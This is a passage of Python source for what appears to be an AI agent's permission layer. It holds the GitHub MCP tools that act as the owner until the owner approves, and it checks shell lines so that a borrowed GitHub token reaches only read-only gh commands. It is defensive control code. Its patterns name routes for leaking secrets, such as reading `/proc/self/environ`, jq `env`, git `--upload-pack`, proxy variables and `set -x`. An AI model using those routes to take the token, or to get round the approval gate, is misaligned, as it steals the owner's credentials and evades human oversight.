        if reason == DEFAULT_PUSH:
            tail += f" {FLOOR_ROUTE}"
        elif reason == PUSH_REPOINTED:
            tail += f" {FLOOR_PUSH_ALONE}"
        elif reason == PUSH_UNCHAINED:
            tail += f" {FLOOR_CHAIN}"
        elif COMMENTING in reason:
            tail += f" {FLOOR_REPLY}"
        said = Gated(f"Denied: {reason}. {tail}")
        said.reason, said.wanted, said.parts = reason.reason, frozenset(wanted), reason.parts
        said.says, said.fills = reason.says, reason.fills
        said.visibility, said.base = reason.visibility, reason.base
        said.repointed = reason.repointed
        return said
    if reason in NEVER_REASONS:
        never = FLOOR_NEVER_DELETED if reason == CREDENTIALS_DELETED else FLOOR_NEVER
        part = PATTERN_SAID.format(part=reason.part) if isinstance(reason, Pointed) else ""
        return f"Denied: {reason}. {never} {part}".rstrip()
    if reason in WORDS_SAID:
        return f"Denied: {reason}. {WORDS_SAID[reason]}"
    return plain_said(reason)


# GitHub's MCP server's tools (0.1.73), as the floor's tiers have their gh commands: those of
# ordinary work run at once, a merge of any PR (Dec 15) and CI (Dec 16) too; a review that
# approves, a comment or reply as the owner (a review that says something: GITHUB_TOOLS_SAY; a
# pending one no one sees yet runs), a public repository, a commit to a default branch not the
# worker's own, and any other write wait for the owner's OK.
GITHUB_TOOLS_FREE = frozenset({
    "create_pull_request", "update_pull_request", "add_issue_comment",
    "add_comment_to_pending_review", "create_pending_pull_request_review",
    "add_pull_request_review_comment_to_pending_review", "request_copilot_review",
    "update_pull_request_branch", "add_reply_to_pull_request_comment", "create_issue",
    "update_issue", "issue_write", "add_sub_issue", "remove_sub_issue", "reprioritize_sub_issue",
    "sub_issue_write", "assign_copilot_to_issue", "fork_repository", "create_branch",
    "run_workflow", "rerun_workflow_run", "rerun_failed_jobs", "cancel_workflow_run",
    "delete_workflow_run_logs", "actions_run_trigger",
    "create_and_submit_pull_request_review", "submit_pending_pull_request_review",
    "pull_request_review_write", "create_repository", "push_files", "create_or_update_file",
    "delete_file", "label_write", "merge_pull_request",
})  # fmt: skip
GITHUB_TOOLS_SAY = frozenset({"add_issue_comment", "add_reply_to_pull_request_comment"})
# Its merge: as MERGES_HELD reads it, the owner's.
GITHUB_TOOLS_MERGE = frozenset({"merge_pull_request"})


def mcp_floor(request: Any, servers: dict | None) -> str | None:
    """The floor on an MCP call: GitHub's writes by their tool (github_tool_refusal), Slack's
    never (a card the owner sends instead)."""
    server = str(getattr(request, "server_name", "") or "")
    tool = str(getattr(request, "tool_name", "") or "")
    read_only = getattr(request, "read_only", False)
    if github_server(server, (servers or {}).get(server)) and not read_only:
        args = getattr(request, "args", None)
        reason = github_tool_refusal(tool or "a tool", args if isinstance(args, dict) else {})
        return floor_said(reason, WANTED.get() or ()) if reason else None
    # Slack's by its server, or by a tool that names Slack (on a server of the agent's own
    # config, which Settings doesn't list).
    slacks = slack_server(server, (servers or {}).get(server)) or SLACK_NAMED.search(tool)
    if slacks and not read_only:
        return f"{SLACK_POST} ({tool or 'a tool'}). {SLACK_ROUTE}"
    return None


# A GitHub MCP tool's card: the tool, then what it does; or the tool, a write the floor doesn't
# know. Its reason is what it does (Worded). With Ask first, any of its writes asks (TOOL_HELD).
TOOL_HELD = "`{tool}` of GitHub's MCP server"
TOOL_HELD_SAYS = "{tool}: {said}"
TOOL_HELD_UNKNOWN = "{tool}, a write the floor doesn't know: it may write to GitHub as the owner"


def tool_held(tool: str, said: str) -> str:
    """`<tool>` of GitHub's MCP server: what it does (TOOL_HELD_SAYS), its reason what it does."""
    return worded(TOOL_HELD_SAYS.format(tool=tool, said=said), said)


def github_tool_refusal(tool: str, args: dict) -> str | None:
    """A GitHub MCP tool's write, by its name and arguments (GITHUB_TOOLS_FREE)."""
    said = TOOL_HELD.format(tool=tool)
    if tool not in GITHUB_TOOLS_FREE:
        return gated(TOOL_HELD_UNKNOWN.format(tool=said))
    if tool in GITHUB_TOOLS_SAY:
        return gated(tool_held(said, COMMENTING))
    if tool in GITHUB_TOOLS_MERGE and MERGES_HELD.get():
        return gated(tool_held(said, MERGING_ASKS))
    if tool == "update_pull_request" and set(args) - MCP_PR_STATE:
        owner, repo, number = (str(args.get(key) or "") for key in ("owner", "repo", "pullNumber"))
        plain = REPO_NAMED.fullmatch(f"{owner}/{repo}") and number.isdigit()
        return pr_edited(f"{owner}/{repo}#{int(number)}".lower() if plain else "")
    event = str(args.get("event") or "").upper()
    method = str(args.get("method") or "").lower()
    reviews = {"create_and_submit_pull_request_review", "submit_pending_pull_request_review",
               "pull_request_review_write"}  # fmt: skip
    if tool in reviews and event == "APPROVE":
        return gated(tool_held(said, APPROVING))
    if tool in reviews and not (
        tool == "pull_request_review_write"
        and (method == "delete_pending" or (method == "create" and not event))
    ):
        # (Posted; a pending one, created or deleted, not.)
        return gated(tool_held(said, COMMENTING))
    if tool == "create_repository" and args.get("private") is not True:
        return gated(tool_held(said, PUBLIC_REPO))
    if tool == "label_write" and str(args.get("method") or "").lower() not in {"create", "update"}:
        return gated(tool_held(said, LABEL_DELETED))  # (As `gh label delete` waits: RC2-3.)
    if tool in {"push_files", "create_or_update_file", "delete_file"}:
        branch = str(args.get("branch") or "")
        repo = github_name(f"{args.get('owner') or ''}/{args.get('repo') or ''}")
        if (not branch or branch in DEFAULT_BRANCHES) and not repo_is_own(repo):
            return gated(tool_held(said, DEFAULT_COMMIT))
    return None


# gh as another of the owner's accounts, as Chief of Staff's own instructions say
# (prompts.py): `GH_TOKEN=$(gh auth token --user <login>) gh …`, or the token exported for
# the gh commands after it (`export GH_TOKEN=$(…); gh pr view 1; gh pr diff 1`). The token
# reaches gh's reads only, whose words are read as gh's (read so, the token as a value): not
# where the line defines gh or sets PATH, nor any other program (`T=$(gh auth token)`, `acme-cli`
# given it), nor a gh that could hand it on (token_kept).
GH_TOKEN_FOR_GH = re.compile(
    r"(?<![\w$])(GH_TOKEN|GITHUB_TOKEN)=(\"?)\$\(\s*gh\s+auth\s+token"
    r"((?:\s+(?:--user|-u|--hostname|-h)(?:=|\s+)[A-Za-z0-9._-]+)*)\s*\)\2"
    r"(?=[ \t]+(?:gh|git)[ \t]|[ \t]*(?:;|&&|\n|$))"
)
GH_KEY_GIVEN = "gh-auth-token-for-gh"
GH_TOKEN_NAMES = frozenset({"GH_TOKEN", "GITHUB_TOKEN"})
GH_REDEFINED = re.compile(
    r"\bfunction\s+gh\b|(?<![\w-])gh\s*\(\s*\)|\b(?:alias|unalias|enable|hash)\b|\bPATH\+?="
)
# What reads the token itself (`$GH_TOKEN`, `${!name}`), and what makes gh or what it runs
# hand it on: the variables that point gh, git, a pager or a proxy elsewhere, or load code
# into a program (set in the line, they'd reach gh); the shell's commands that set them
# (export, source, eval…) or print what it runs (`set -x`).
GH_TOKEN_READ = re.compile(r"\$\{?[#!]?(?:GH_TOKEN|GITHUB_TOKEN)\b|\$\{!")
GH_TOKEN_ENV = re.compile(
    r"(?:GH|GITHUB|GIT|GO|SSL|SSH|CURL|XDG|LD|DYLD|LESS|NODE|PYTHON|BASH)\w*|\w*(?i:proxy)\w*"
    r"|PATH|HOME|PAGER|MANPAGER|EDITOR|VISUAL|BROWSER|ENV|SHELL|SHELLOPTS|IFS|PS4|TERM|TMPDIR"
    r"|PROMPT_COMMAND|NO_COLOR|CLICOLOR\w*"
)
GH_TOKEN_SHELL = frozenset({
    "export", "declare", "typeset", "readonly", "local", "source", ".", "eval", "exec", "set",
    "shopt", "trap", "env", "printenv", "compgen", "read", "mapfile", "readarray",
})  # fmt: skip
GH_TOKEN_SET = re.compile(r"[+-][euo]+|pipefail|errexit|nounset")  # (`set -euo pipefail`.)
# What may run where the token is exported: gh's reads (gh_keeps_token), programs that only
# print or count text they're given (none reads a variable, runs one, or is given one), and jq
# whose filter reads no environment (JQ_CODE, GH_JQ_ENV).
GH_TOKEN_TEXT = frozenset({
    "head", "tail", "grep", "egrep", "fgrep", "wc", "cut", "uniq", "sort", "tr", "nl",
    "column", "cat", "echo", "printf", "true", "false", ":", "sleep", "test", "[", "cd",
    "unset", "tee",
})  # fmt: skip
# The shell's words around commands (`if gh …; then echo …; fi`, `for n in 1 2; do`).
SHELL_KEYWORDS = frozenset(
    {"if", "then", "else", "elif", "fi", "do", "done", "while", "until", "for", "!", "{", "}"}
)
# What gh hands its environment on to (git, an extension, an alias, a codespace, a browser),
# or prints the token from: not given the token. gh's jq reads the environment (`env`,
# `$ENV`).
GH_TOKEN_RUNS = frozenset({
    "auth", "extension", "ext", "alias", "codespace", "config", "copilot", "preview", "browse",
})  # fmt: skip
GH_WEB = frozenset({"-w", "--web"})
# git given the token (git_keeps_token, token_line_plain): its commands that run no program they
# are given, the options that would, a clone's options that run nothing, where code for git
# to run lives, and the programs a line whose git gets the token may run at all.
GIT_TOKEN_COMMANDS = frozenset({
    "checkout", "switch", "branch", "add", "commit", "push", "fetch", "pull", "status", "log",
    "diff", "show", "rev-parse", "remote", "restore", "reset", "tag", "ls-files", "ls-remote",
    "merge-base", "rev-list", "describe", "cat-file", "symbolic-ref", "mv", "rm", "grep",
    "blame", "shortlog", "merge", "cherry-pick", "revert", "stash",
})  # fmt: skip
# A branch-making option of git checkout/switch past its switches (`-qb X`), or stuck (`-bX`).
BRANCH_MAKES = re.compile(r"-[qfm]*([bBcC])(.*)")
GIT_TOKEN_RUNS = re.compile(r"--(?:upload-pack|receive-pack|exec|template|config)\b")
CLONE_VALUED = frozenset({"-b", "--branch", "--depth", "--origin", "-o", "--shallow-since",
                          "--shallow-exclude", "--filter"})  # fmt: skip
CLONE_SAFE = CLONE_VALUED | {"-q", "--quiet", "-v", "--verbose", "--progress",
                             "--single-branch", "--no-single-branch", "--no-tags", "--sparse",
                             "-n", "--no-checkout"}  # fmt: skip
GIT_CODE_PLACE = re.compile(r"(?:^|[\s/'\"=:])(?:\.git|hooks)(?:[\s/'\";&|)]|$)", re.IGNORECASE)
GH_TOKEN_LINE = GH_TOKEN_TEXT | {"", "export", "cd", "mkdir", "gh", "git", "jq", "for"}
GH_JQ_ENV = re.compile(r"\$ENV\b|(?<![\w.$\"-])env\b")
# jq's code from elsewhere (a file, a module), which could read the environment unseen.
JQ_CODE = re.compile(r"-[a-zA-Z]*[fL]|--from-file|--library-path|.*\b(?:import|include)\b")
FORCE_ELSEWHERE = "a force push to a branch that is not one of yours"


def token_for_gh(command: str, cwd: str = "") -> str:
    """A line with the token `$(gh auth token --user <login>)` read as a value where it goes
    to gh's reads only, or to git in a repository the line clones (GH_TOKEN_FOR_GH,
    token_kept); as it is anywhere else, where it is refused (`gh auth token`), or where the
    line could make `gh` another program."""
    if "auth" not in command or GH_REDEFINED.search(command) or GH_TOKEN_READ.search(command):
        return command
    given = GH_TOKEN_FOR_GH.sub(rf"\1=\2{GH_KEY_GIVEN}\2", command)
    return given if given != command and token_kept(given, cwd) else command


def token_kept(line: str, cwd: str = "") -> bool:
    """Whether the token, where this line gives it (GH_KEY_GIVEN), reaches only gh commands
    that read and can't hand it on: the gh it is set for (`GH_TOKEN=… gh`), and once the
    line exports it, every command after (gh's reads, programs that print text only, and git
    in a repository the line clones: git_keeps_token, token_line_plain). No command of the
    line changes what reaches those (GH_TOKEN_SHELL, GH_TOKEN_ENV)."""
    try:
        commands = line_commands(line)
    except TooComplexError:
        return False
    exported = gitted = False
    known: dict[str, str] = {}
    clones: set[str] = set()  # (Where the line clones to, as `cd` names it.)
    inside = False  # (The shell is in one of them.)
    here: Path | None = Path(cwd) if cwd else None
    for words, rest in commands:
        body = list(words)
        while body and body[0] in SHELL_KEYWORDS:
            body.pop(0)
        lead: dict[str, str] = {}
        while body and (isinstance(body[0], Assignment) or ASSIGNMENT.match(body[0])):
            name, _, value = body.pop(0).partition("=")
            lead[name.rstrip("+")] = value
        token = {name for name, value in lead.items() if GH_KEY_GIVEN in value}
        program = body[0] if body else ""
        if program == "export" and not lead and len(body) == 2:
            name, _, value = body[1].partition("=")
            if name in GH_TOKEN_NAMES and value == GH_KEY_GIVEN:
                exported = True  # (`export GH_TOKEN=$(gh auth token …)`: for what follows.)
                continue
        if any(GH_KEY_GIVEN in word for word in body) or token - GH_TOKEN_NAMES:
            return False  # (The token as another program's word, or another variable's.)
        if not body:  # (Assignments only, which stay set; `done`, `fi`.)
            if any(GH_TOKEN_ENV.fullmatch(name) for name in set(lead) - GH_TOKEN_NAMES):
                return False
            exported |= bool(token)  # (`GH_TOKEN=…; gh`: a GH_TOKEN exported already.)
            known |= {k: v for k, v in lead.items() if PLAIN_VALUE.fullmatch(v)}
            continue
        if words[:1] == ("for",):
            continue  # (Its values; what they substitute is read as a command of its own.)
        if program in GH_TOKEN_SHELL and not (
            program == "set" and all(GH_TOKEN_SET.fullmatch(word) for word in body[1:])
        ):
            return False
        if program == "cd":
            inside, here = moved_into(body[1:], clones, inside, here)
        cloned = clone_folder(body)
        if cloned:
            if here is None or (here / cloned).exists():
                return False  # (A folder there already: git would run in it, not in a clone.)
            clones.add(cloned)
        if not (token or exported):
            continue  # (The token reaches no command of this one.)
        if set(lead) - GH_TOKEN_NAMES or list(rest) != body:
            return False  # (`HTTPS_PROXY=… gh`, `env … gh`, `nice gh`: what it runs, changed.)
        if program == "gh":
            if not gh_keeps_token(body[1:]):
                return False
        elif program == "git":
            if not git_keeps_token(body[1:], inside, clones):
                return False
            gitted = True
        elif program == "jq" and not token:
            if any(JQ_CODE.match(word) or GH_JQ_ENV.search(word) for word in body[1:]):
                return False  # (`jq -n env`, `jq -f x.jq`: the environment, or code unread.)
        elif (
            token
            or program not in GH_TOKEN_TEXT | {"mkdir"}
            or any(word.startswith("--compress") or "/proc" in word for word in body)
        ):
            return False  # (`sort --compress-program`; `cat /proc/self/environ`.)
    if gitted:  # (Nothing else in the line may put code where that git runs it.)
        return token_line_plain(line, known) and all(
            line_program(words) in GH_TOKEN_LINE for words, _ in commands
        )
    return True


def line_program(words: Iterable[str]) -> str:
    """A command's program past the shell's words and its assignments ("" for none; `for`'s
    head is `for`)."""
    words = list(words)
    if words[:1] == ["for"]:
        return "for"
    for word in words:
        if word in SHELL_KEYWORDS or isinstance(word, Assignment) or ASSIGNMENT.match(word):
            continue
        return word
    return ""


def moved_into(
    given: list[str], clones: set[str], inside: bool, here: Path | None
) -> tuple[bool, Path | None]:
    """Where `cd` takes the shell (token_kept): into a folder the line cloned to, or on inside
    one (a folder in it), or elsewhere; `here`, None once not known."""
    target = (given[0].rstrip("/") if len(given) == 1 else "").removeprefix("./")
    if (
        not target
        or not PLAIN_VALUE.fullmatch(target)
        or target[:1] in "-~"
        or ".." in target.split("/")
    ):
        return False, None
    place = Path(target) if target[:1] == "/" else (here / target if here else None)
    if target in clones:
        return True, place
    return inside and target[:1] != "/", place


def clone_folder(words: list[str]) -> str:
    """The folder a `gh repo clone` or `git clone` makes (its name as given, or the
    repository's), "" for none."""
    if words[:3] == ["gh", "repo", "clone"]:
        given = words[3:]
    elif words[:2] == ["git", "clone"]:
        given = words[2:]
    else:
        return ""
    given = given[: given.index("--")] if "--" in given else given
    named = [w for at, w in enumerate(given) if w[:1] != "-" and given[at - 1] not in CLONE_VALUED]
    if not named:
        return ""
    if len(named) > 1:
        return named[1].rstrip("/")
    base = re.split(r"[/:]", named[0].rstrip("/"))[-1]
    return base.removesuffix(".git")


def git_keeps_token(words: Iterable[str], inside: bool, clones: Iterable[str] = ()) -> bool:
    """Whether git, given the owner's token, runs nothing of the worker's with it: a clone (of
    options that run nothing: CLONE_SAFE), or one of git's commands that run no program it is
    given (GIT_TOKEN_COMMANDS: no `--upload-pack`, `--exec`, merge strategy) in a repository
    the line cloned (its hooks and configuration: none of the worker's yet)."""
    words = list(words)
    at = 0
    while at < len(words) and words[at][:1] == "-":
        if words[at] == "-C" and at + 1 < len(words):
            inside = words[at + 1].rstrip("/").removeprefix("./") in set(clones)
            at += 2  # (`git -C repo push`: in the clone, as `cd repo` is.)
            continue
        if words[at] not in {"--no-pager", "-P", "--no-optional-locks"}:
            return False  # (`-c`, `--exec-path`, `--git-dir`…: elsewhere, or run.)
        at += 1
    if at >= len(words):
        return True
    command, given = words[at], words[at + 1 :]
    if command == "clone":
        return clone_safe(given, True)
    if not inside or command not in GIT_TOKEN_COMMANDS:
        return False
    if any(GIT_TOKEN_RUNS.match(word) for word in given):
        return False
    if command in {"merge", "pull", "cherry-pick", "revert"} and any(
        word == "--strategy" or word.startswith(("--strategy=", "-s")) for word in given
    ):
        return False
    return not (command == "ls-remote" and "-u" in given)


def clone_safe(given: list[str], named: bool) -> bool:
    """A clone's words that run nothing (CLONE_SAFE options; a repository that is not a
    transport's `x::…`); `named`: its repository and folder among them (else options only, as
    gh passes them on past `--`)."""
    at = 0
    while at < len(given):
        word = given[at]
        at += 1
        if word == "--" and named:
            continue
        if word[:1] != "-":
            if not named or "::" in word or word.startswith("ext:"):
                return False
            continue
        name = word.partition("=")[0]
        if name not in CLONE_SAFE:
            return False
        if name in CLONE_VALUED and "=" not in word:
            at += 1
    return True


def token_line_plain(line: str, known: dict[str, str]) -> bool:
    """A line whose git is given the token: read as the shell reads it, no glob, brace,
    backslash or substitution unquoted, each variable one it set to a plain value, and no
    `.git` or `hooks` folder named (where code could be put for git to run)."""
    text: list[str] = []
    quote, at = "", 0
    while at < len(line):
        char = line[at]
        if quote == "'":
            quote = "" if char == "'" else quote
        elif char == "\\" or char == "`":
            return False
        elif char == "$":
            used = re.match(r"\$(?:\{(\w+)\}|(\w+))", line[at:])
            if not used or (used[1] or used[2]) not in known:
                return False
            text.append(known[used[1] or used[2]])
            at += len(used[0])
            continue
        elif quote == '"':
            quote = "" if char == '"' else quote
        elif char in "'\"":
            quote = char
        elif char in "*?[{(":
            return False  # (A glob, a brace, a subshell or `<(…)`: what it makes, not read.)
        text.append(char)
        at += 1
    return not GIT_CODE_PLACE.search("".join(text))


def gh_keeps_token(words: Iterable[str]) -> bool:
    """Whether gh, given the owner's token, keeps it: it runs no other program that gets it
    (GH_TOKEN_RUNS; `gh pr checkout` runs git in the worker's own checkout, its hooks; git's
    options past `--` for a clone; a browser) and its jq reads no environment (GH_JQ_ENV)."""
    words = list(words)
    path, _ = gh_path(words)
    if (path[:1] and path[0] in GH_TOKEN_RUNS) or path[:2] == ["pr", "checkout"]:
        return False
    if "--" in words and not (
        path[1:2] == ["clone"] and clone_safe(words[words.index("--") + 1 :], False)
    ):
        return False  # (git's options for a clone: those that run nothing.)
    if GH_WEB & set(words):
        return False
    for at, word in enumerate(words):
        if word.startswith("--jq="):
            value = word[5:]
        elif word == "--jq" or (word[:1] == "-" and word[1:2] != "-" and "q" in word):
            value = word[word.index("q") + 1 :] if word != "--jq" else ""
            value = value or (words[at + 1] if at + 1 < len(words) else "")
        else:
            continue
        if GH_JQ_ENV.search(value):  # (`-q env.GH_TOKEN`, `-iq '$ENV'`, `--jq=env`.)
            return False
    return True


def floor_line(
    command: str,
    cwd: str,
    own: frozenset[str],
    request: Any,
    depth: int = 0,
    folders: Iterable[str] = (),
) -> str | None:
    """The floor's reading of a command line: what it can't read (floor_unread), what it says
    of git and gh (floor_shell), and the lines a heredoc feeds a shell, read as lines of their
    own (MOST_NESTED deep). A line that sends gh to another host than github.com does so for
    the lines it feeds too (other_host)."""
    if depth > MOST_NESTED:
        return TOO_COMPLEX
    elsewhere = HOST_ELSEWHERE.set(HOST_ELSEWHERE.get() or other_host(command))
    try:
        command = token_for_gh(command, cwd)
        if reason := floor_unread(command, cwd, own, depth, folders):
            return reason
        if reason := owner_cards(command, cwd):
            return reason  # (Publishing, the home folder deleted: a card in every mode.)
        # (Read unquoted too: the shell runs `"g"it` and `g\h` as git and gh.)
        named = floor_named(command) or floor_named(squashed(command))
        if named and (reason := floor_shell(command, cwd, own, request)):
            if reason in {FORCE_ELSEWHERE, REWRITE} and folders:
                _, pushed = branches_made(command, cwd, folders)
                reason = floor_shell(command, cwd, own | pushed, request)
            if reason:
                return reason
        for script in dict.fromkeys(fed_scripts(command) or []):
            if reason := floor_line(script, cwd, own, request, depth + 1, folders):
                return reason
        return None
    finally:
        HOST_ELSEWHERE.reset(elsewhere)


def branches_made(command: str, cwd: str, folders: Iterable[str]) -> tuple[frozenset, frozenset]:
    """The branches a worker made itself in the repositories a line works in (its folder, a
    `cd` or `-C` of it) that are in its own folders (`folders`: its workspace, its checkouts;
    never the owner's): read from git's files there now (made_by_worker): those it made, and
    of them those its own push put on a remote first."""
    roots = [os.path.realpath(folder) for folder in folders if folder]
    places, here = {cwd, *roots}, cwd
    for root in roots:  # (A clone it made in its workspace: `gh pr create -R o/r -H x` there.)
        try:
            places |= {str(path) for path in Path(root).iterdir() if (path / ".git").exists()}
        except OSError:
            continue
    runs: list[tuple[str, ...]] = []
    with contextlib.suppress(TooComplexError):
        runs = [rest for _, rest in line_commands(command)]
    for rest in runs:
        name = rest[0] if rest else ""
        if name == "cd" and len(rest) > 1 and not made_up(rest[1]):
            here = str(Path(here) / Path(rest[1]).expanduser())
            places.add(here)
        elif program_of(name) == "git" and "-C" in rest[1:-1]:
            folder = rest[rest.index("-C") + 1]
            if not made_up(folder):
                places.add(str(Path(here) / Path(folder).expanduser()))
    made: set[str] = set()
    pushed: set[str] = set()
    for place in places:
        real = os.path.realpath(place)
        inside = any(real == root or real.startswith(root + os.sep) for root in roots)
        if inside and (found := git_folders(real)):
            mine, first = made_by_worker(*found)
            made |= mine
            pushed |= first
    return frozenset(made), frozenset(pushed)


def made_by_worker(own: Path, common: Path) -> tuple[set[str], set[str]]:
    """The branches a repository's own reflogs say were made here (`branch: Created from …`,
    but from a remote's branch of the same name), and that no remote had before: none of its
    remote-tracking refs has that name, or the first entry of one's reflog is `update by
    push`; and of them, those a push of here put on a remote first. In a worktree of another
    checkout (`own`, its git folder, not `common`: the owner's, which holds every worktree's
    branches), only those this worktree moved to (its HEAD's reflog)."""
    moved = None
    if own != common:
        try:
            moved = set(
                re.findall(
                    r"\tcheckout: moving from \S+ to (\S+)",
                    (own / "logs" / "HEAD").read_text(errors="replace"),
                )
            )
        except OSError:
            moved = set()
    heads = common / "logs" / "refs" / "heads"
    remotes = common / "refs" / "remotes"
    try:
        packed = (common / "packed-refs").read_text(errors="replace")
    except OSError:
        packed = ""
    made: set[str] = set()
    pushed: set[str] = set()
    try:
        logs = [log for log in heads.rglob("*") if log.is_file()]
    except OSError:
        return made, pushed
    names = {path.name for path in remotes.iterdir()} if remotes.is_dir() else set()
    names |= set(re.findall(r" refs/remotes/([^/\s]+)/", packed))
    for log in logs:
        name = log.relative_to(heads).as_posix()
        if moved is not None and name not in moved:
            continue  # (Another worktree's: the owner's own.)
        first = first_reflog(log)
        source = first.removeprefix("branch: Created from ").strip()
        orphan = first.startswith("commit (initial)")  # (`--orphan`: its first commit.)
        if not orphan and (first == source or source == name or source.endswith(f"/{name}")):
            continue  # (Cloned, or out of a remote's branch of its name: not the worker's.)
        tracked = [
            remote
            for remote in names
            if (remotes / remote / name).is_file() or f" refs/remotes/{remote}/{name}\n" in packed
        ]
        firsts = [first_reflog(common / "logs" / "refs" / "remotes" / r / name) for r in tracked]
        if any(entry != "update by push" for entry in firsts):
            continue  # (A remote had it before any push of here: someone else's.)
        made.add(name)
        if firsts:
            pushed.add(name)
    return made, pushed


def first_reflog(log: Path) -> str:
    """The message of a reflog's first entry; "" with none."""
    try:
        with log.open(errors="replace") as file:
            line = file.readline()
    except OSError:
        return ""
    return line.partition("\t")[2].strip()


def head_is_own(folders: Iterable[str], own: Iterable[str], branch: str, sha: str) -> bool:
    """Whether a PR's head on GitHub (its `branch`, at commit `sha`) is the worker's own work
    (0.1.73, RC1-1): one of its own branches (its checkouts', or one it made itself in its own
    folders: branches_made) that holds that commit in one of them (`git merge-base
    --is-ancestor`): nothing on GitHub's branch that its own lacks. Asked of git in at most
    MOST_FOLDERS of them; anything it can't tell, not."""
    if not FULL_SHA.fullmatch(sha) or not REF_NAME.fullmatch(branch):
        return False
    roots = list(dict.fromkeys(os.path.realpath(folder) for folder in folders if folder))
    if not roots:
        return False
    if branch not in set(own) | branches_made("", roots[0], roots)[0]:
        return False
    places = list(roots)
    for root in roots:  # (A clone it made in its workspace, as branches_made reads.)
        with contextlib.suppress(OSError):
            places += sorted(str(path) for path in Path(root).iterdir() if (path / ".git").exists())
    for place in list(dict.fromkeys(places))[:MOST_FOLDERS]:
        found = git_output(
            ["-C", place, "merge-base", "--is-ancestor", sha, f"refs/heads/{branch}"], 0
        )
        if found is not None and found[0] == 0:
            return True
    return False


def floor_needs_git(request: Any) -> bool:
    """Whether the floor's check of this request may ask git (a push's branch, an alias, the
    repository gh works on there): such a check runs aside, never holding up the rest
    (Events.floor)."""
    command = getattr(request, "full_command_text", "") or ""
    if getattr(request, "kind", "") != "shell":
        return False
    unquoted = squashed(command)
    if re.search(r"\bgh\b", unquoted):
        return True
    if not re.search(r"\bgit\b", unquoted):
        return False
    return may_push(command) or may_alias(unquoted)


# A repository on GitHub as gh names one (`owner/repo`, `HOST/owner/repo`, its URL), and as a
# git remote's URL does (github.com's only).
GITHUB_NAMED_REPO = re.compile(
    r"(?i)(?:(?:https?://)?(?:www\.)?github\.com/|[\w.-]+\.[\w.-]+/)?([\w.-]+)/([\w.-]+?)"
    r"(?:\.git)?/?"
)
GITHUB_REMOTE = re.compile(
    r"(?i)(?:(?:https?|git|ssh)://(?:[^@/\s]+@)?(?:www\.)?github\.com(?::\d+)?/|"
    r"(?:[\w.-]+@)?github\.com:/?)([\w.-]+)/([\w.-]+?)(?:\.git)?/?"
)
# What of git's configuration says where a push goes on GitHub (remotes_of).
REMOTE_SETTINGS = (
    r"^(remote\..+\.(url|pushurl|gh-resolved)|url\..+\.(insteadof|pushinsteadof)"
    r"|remote\.pushdefault|branch\..+\.(remote|pushremote))$"
)
# `gh repo create`'s options that take a value.
REPO_CREATE_VALUED = frozenset({"-d", "--description", "-h", "--homepage", "-g", "--gitignore",
                                "-l", "--license", "-p", "--template", "-r", "--remote", "-s",
                                "--source", "-t", "--team"})  # fmt: skip
# What may take a line's git to another folder or repository (line_remotes).
LINE_MOVES = re.compile(r"\b(?:cd|pushd|popd|GIT_DIR|GIT_WORK_TREE)\b|\s-C\b|--git-dir|--work-tree")
# What may take a line's gh to another repository than its folder's.
FLOOR_MOVES = re.compile(r"\b(?:cd|pushd|popd|GH_REPO)\b", re.IGNORECASE)  # (Read squashed.)
REMOTES: contextvars.ContextVar[dict[str, "Remotes | None"] | None] = contextvars.ContextVar(
    "REMOTES", default=None
)


def github_name(text: str) -> str:
    """A repository as gh names it ("owner/repo", lowercase), "" for none."""
    found = (
        GITHUB_NAMED_REPO.fullmatch(text.strip()) if text and not UNSETTLED.search(text) else None
    )
    return f"{found[1]}/{found[2]}".lower() if found else ""


def remote_repo(url: str) -> str:
    """The GitHub repository a git URL names ("owner/repo", lowercase), "" for another's."""
    found = GITHUB_REMOTE.fullmatch(url.strip()) if url and not UNSETTLED.search(url) else None
    return f"{found[1]}/{found[2]}".lower() if found else ""


@dataclass
class Remotes:
    """Where a folder's remotes go, as git's configuration says (remotes_of): their URLs and
    push URLs by name, the rewrites of URLs (`insteadOf`, `pushInsteadOf`: prefix and base), the
    remote a bare push goes to (`remote.pushDefault`, the branches' remotes), and gh's choice."""

    urls: dict[str, list[str]] = field(default_factory=dict)
    pushurls: dict[str, list[str]] = field(default_factory=dict)
    insteadof: list[tuple[str, str]] = field(default_factory=list)
    pushinsteadof: list[tuple[str, str]] = field(default_factory=list)
    pushdefault: str = ""
    branch_remotes: set[str] = field(default_factory=set)
    resolved: list[str] = field(default_factory=list)

    def push_urls(self, name: str) -> list[str]:
        """Where a push to this remote (or URL) goes, as git rewrites it."""
        if name in self.pushurls:
            return [rewritten(url, self.insteadof) for url in self.pushurls[name]]
        urls = self.urls.get(name) or ([name] if "/" in name or ":" in name else [])
        return [rewritten(url, self.pushinsteadof or self.insteadof) for url in urls]

    def bare(self) -> set[str]:
        """The remotes a push that names none may go to: the branches' own, remote.pushDefault,
        else origin."""
        return (self.branch_remotes | {self.pushdefault or "origin"}) if self.urls else set()


def rewritten(url: str, rules: list[tuple[str, str]]) -> str:
    """A URL as git rewrites it: the longest prefix a rule names, put in its base's place."""
    best = max((rule for rule in rules if url.startswith(rule[0])), key=lambda r: len(r[0]),
               default=None)  # fmt: skip
    return best[1] + url[len(best[0]) :] if best else url


def remotes_of(folder: str) -> "Remotes | None":
    """Remotes of a folder's configuration, asked of git once a folder during a check; None
    when git can't say."""
    cache = REMOTES.get()
    if cache is not None and folder in cache:
        return cache[folder]
    found = None
    if folder and not UNSETTLED.search(folder):
        found = git_output(
            ["-C", folder, "config", "--null", "--get-regexp", REMOTE_SETTINGS], MOST_SETTINGS
        )
    seen: Remotes | None = None
    if found is not None and (found[0] == 0 or (found[0] == 1 and not found[1])):
        seen = Remotes()
        for entry in found[1].split(b"\0")[:-1]:
            key, _, value = entry.decode(errors="surrogateescape").partition("\n")
            lower = key.lower()
            if lower.startswith("remote.") and lower.endswith(".pushurl"):
                seen.pushurls.setdefault(key[7:-8], []).append(value)
            elif lower.startswith("remote.") and lower.endswith(".url"):
                seen.urls.setdefault(key[7:-4], []).append(value)
            elif lower.startswith("remote.") and lower.endswith(".gh-resolved"):
                seen.resolved += [key[7:-12]] if value == "base" else []
            elif lower == "remote.pushdefault":
                seen.pushdefault = value
            elif lower.startswith("url.") and lower.endswith(".pushinsteadof"):
                seen.pushinsteadof.append((value, key[4:-14]))
            elif lower.startswith("url.") and lower.endswith(".insteadof"):
                seen.insteadof.append((value, key[4:-10]))
            elif lower.startswith("branch."):
                seen.branch_remotes.add(value)
    if cache is not None:
        cache[folder] = seen
    return seen


def line_remotes(command: str, cwd: str = "") -> dict[str, tuple[str, str]]:
